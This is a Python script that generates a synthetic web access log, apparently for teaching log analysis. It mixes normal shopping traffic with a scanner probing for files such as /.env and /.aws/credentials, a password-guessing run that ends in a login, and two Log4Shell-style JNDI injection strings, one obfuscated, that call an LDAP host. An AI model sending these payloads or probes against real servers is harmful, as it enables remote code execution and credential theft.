#!/usr/bin/env python3
"""web server log"""

import random
from datetime import datetime, timedelta

rnd =random.Random(7)
start = datetime(2026, 11, 14, 9, 0, 0)
UA = '"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)"'
lines = []

def log(t, ip, method, path, status, size, ua=UA):
        stamp = (start + timedelta(seconds=t)).strftime("%d/%b/%Y:%H:%M:%S +0900")
        lines.append((t,f'{ip} - - [{stamp}] "{method} {path} HTTP/1.1" {status} {size} "-" {ua}'))

#1. Normal shoppers, 09:00 - 12:00
pages = ["/", "/products", "/products/12", "/products/31", "/cart", "/search?q=apple", "/static/app.js"]
for _ in range(320):
        ip = "198.51.100." + rnd.choice(["10","23","42","57","88","101"])
        log(rnd.randint(0,10800), ip, "GET", rnd.choice(pages), rnd.choice([200] * 9+ [304]), rnd.randint(900,9000))

#2. A scanner looking for forgotten files, 10:02
probes = ["/admin", "/.env", "/.git/config", "/wp-login.php", "/phpmyadmin/", "/backup.zip", "/config.php", "/server-status", "/.aws/credentials", "/robots.txt"]
for i, path in enumerate(probes *6):
        log(3720 + i * 2, "192.0.2.66", "GET", path, 200 if path == "/robots.txt" else 404,210, '"Mozilla/5.0 (compatible; LabScanner/1.0)"')

#3. Password gussing on the login form, 10:30, then success
for i in range(40):
        log(5400 + i * 15, "203.0.113.77", "POST", "/login", 401, 512)
log(6015, "203.0.113.77", "POST", "/login", 302,0)
log(6020, "203.0.113.77", "GET", "/account", 200,4410)
log(6031, "203.0.113.77", "GET", "/account/orders", 200, 7302)

#4. Log4Shell-style probes hidden in the User-Agent, 11:12
log(7920, "203.0.113.200", "GET", "/", 200, 5120, '"${jndi:ldap://203.0.113.200:1389/a}"')
log(7925, "203.0.113.200", "GET", "/", 200, 5120, '"${${lower:j}ndi:ldap://203.0.113.200:1389/a}"')

with open("access.log", "w") as f:
        for _, line in sorted(lines):
                f.write(line + "\n")
print(f"Wrote {len(lines)} lines to access.log")
